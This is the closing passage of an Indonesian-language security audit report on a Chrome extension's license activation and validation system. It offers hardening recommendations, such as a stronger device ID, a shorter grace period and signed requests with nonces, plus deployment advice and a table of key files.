3. **Minimal**: Deteksi perubahan device ID dan invalidasi lisensi

```typescript
// Perbaikan: gunakan multiple storage keys
const DEVICE_UUID_KEY = "texty_device_uuid"
const DEVICE_INSTALL_KEY = "texty_device_install_ts"

export const getDeviceId = async (): Promise<string> => {
  let uuid = await storage.get<string>(DEVICE_UUID_KEY)
  let installTs = await storage.get<number>(DEVICE_INSTALL_KEY)
  
  if (!uuid || !installTs) {
    uuid = crypto.randomUUID()
    installTs = Date.now()
    await storage.set(DEVICE_UUID_KEY, uuid)
    await storage.set(DEVICE_INSTALL_KEY, installTs)
  }
  
  // Gabungkan semua entropy
  const entropy = `${chrome.runtime.id}:${uuid}:${installTs}`
  // Hash untuk device ID final
  const encoder = new TextEncoder()
  const hashBuffer = await crypto.subtle.digest("SHA-256", encoder.encode(entropy))
  // ...
}
```

---

#### [R8] Kurangi Grace Period

**File:** `app/src/services/license.ts:168-169`  
**Tindakan:** 30 hari terlalu panjang. Kurangi menjadi **3-7 hari** — cukup untuk mengakomodasi masalah konektivitas tanpa memberi window of abuse yang besar.

```typescript
// Sebelumnya: 30 hari
if (daysSinceValidation > 30) {

// Rekomendasi: 7 hari (1 siklus validasi)
if (daysSinceValidation > 7) {
```

Atau, **pendekatan lebih baik**: hapus grace period untuk kasus `valid: false` yang eksplisit dari server. Grace period hanya untuk kasus network error.

```typescript
if (!data.valid) {
  // Server secara eksplisit menolak — jangan kasih grace period
  const freeLicense: License = { tier: "free" }
  await setLicense(freeLicense)
  return freeLicense
}
// Grace period hanya untuk network error
catch (error) {
  // Kembalikan license cached
  return license
}
```

---

#### [R9] Tambahkan Nonce untuk Mencegah Replay

**File:** `web/src/app/api/license/*/route.ts`, `app/src/services/license.ts`  
**Tindakan:** Tambahkan timestamp + HMAC signature ke setiap request:

```typescript
// Client-side
const timestamp = Date.now().toString()
const nonce = crypto.randomUUID()
const signature = await signRequest(key, deviceId, timestamp, nonce)

await fetch(url, {
  method: "POST",
  body: JSON.stringify({ key, deviceId, timestamp, nonce, signature })
})
```

```typescript
// Server-side
if (Math.abs(Date.now() - parseInt(timestamp)) > 5 * 60 * 1000) {
  return NextResponse.json({ valid: false, reason: 'EXPIRED' }, { status: 400 })
}
// Verify nonce hasn't been used (store in Redis with TTL)
// Verify HMAC signature
```

---

### 6.3 Prioritas MEDIUM

- **[R10]** Gunakan `@upstash/ratelimit` SDK daripada fetch manual ke Redis
- **[R11]** Tambahkan `/api/v1/` prefix untuk API versioning
- **[R12]** Validasi format key (`/^TXTY-[A-Z2-7]{4}-[A-Z2-7]{4}-[A-Z2-7]{4}-[A-Z2-7]{4}$/`) sebelum hashing
- **[R13]** Tambahkan `Content-Type` header check di endpoint
- **[R14]** Konfigurasi timeout per-endpoint (aktivasi bisa 12s, validasi 8s)

### 6.4 Prioritas LOW

- **[R15]** Seragamkan error response format di semua endpoint
- **[R16]** Tambahkan `X-Request-ID` header untuk tracing
- **[R17]** Setup monitoring/alerting untuk anomali rate limit

---

### 6.5 Rekomendasi Deployment Chrome Web Store

1. **Jangan publish sebelum CRITICAL issues diselesaikan (R1-R4)**
2. **Minimal obfuscation:** Gunakan minifier/uglifier yang sudah ada di Plasmo build. Jangan tambahkan obfuscation layer — ini membuat debugging sulit dan tidak menambah keamanan signifikan.
3. **Environment variables:** Verifikasi bahwa `PLASMO_PUBLIC_API_BASE` mengarah ke production URL sebelum build
4. **CSP:** CSP saat ini sudah cukup ketat untuk production
5. **Permission justification:** Chrome Web Store akan meminta penjelasan untuk `host_permissions`. Siapkan justifikasi untuk `https://texty.algorhytme.site/api/license/*`
6. **Manifest:** Tidak ada `key` field — Chrome akan mengassign extension ID saat publish. Setelah publish, tambahkan `key` field agar ID stabil untuk development.

---

## 7. Lampiran: Referensi File

| File | Baris Kunci | Fungsi |
|------|------------|--------|
| `app/src/services/license.ts` | 15-17, 22-24, 41-60, 92-126, 131-222, 227-253 | Client license logic |
| `app/src/background/index.ts` | 7-9, 18-35, 66-81 | Periodic validation, install handler |
| `app/package.json` | 52-61 | Permissions, CSP, host_permissions |
| `web/src/lib/license.ts` | 5-50, 56-87, 112-137 | Key generation, HMAC hashing, device ID hashing |
| `web/src/lib/rate-limit.ts` | 46-102 | Rate limiting (Upstash + fallback) |
| `web/src/lib/supabase/server.ts` | 3-18 | Database client (service_role) |
| `web/src/lib/email/license.ts` | 9-105 | Email pengiriman license key |
| `web/src/app/api/license/activate/route.ts` | 17-201 | Activation endpoint |
| `web/src/app/api/license/validate/route.ts` | 17-166 | Validation endpoint |
| `web/src/app/api/license/deactivate/route.ts` | 17-136 | Deactivation endpoint |
| `web/src/app/api/webhooks/lemonsqueezy/route.ts` | 29-373 | Webhook handler |
| `web/.env.local` | 1-38 | **Production secrets** ⚠️ |
| `web/.env.example` | 17 | **Real LICENSE_HASH_SECRET** ⚠️ |

---

**Akhir Laporan.**  
Untuk pertanyaan atau klarifikasi temuan spesifik, refer ke nomor temuan (C1-C4, H1-H7, M1-M5, L1-L3).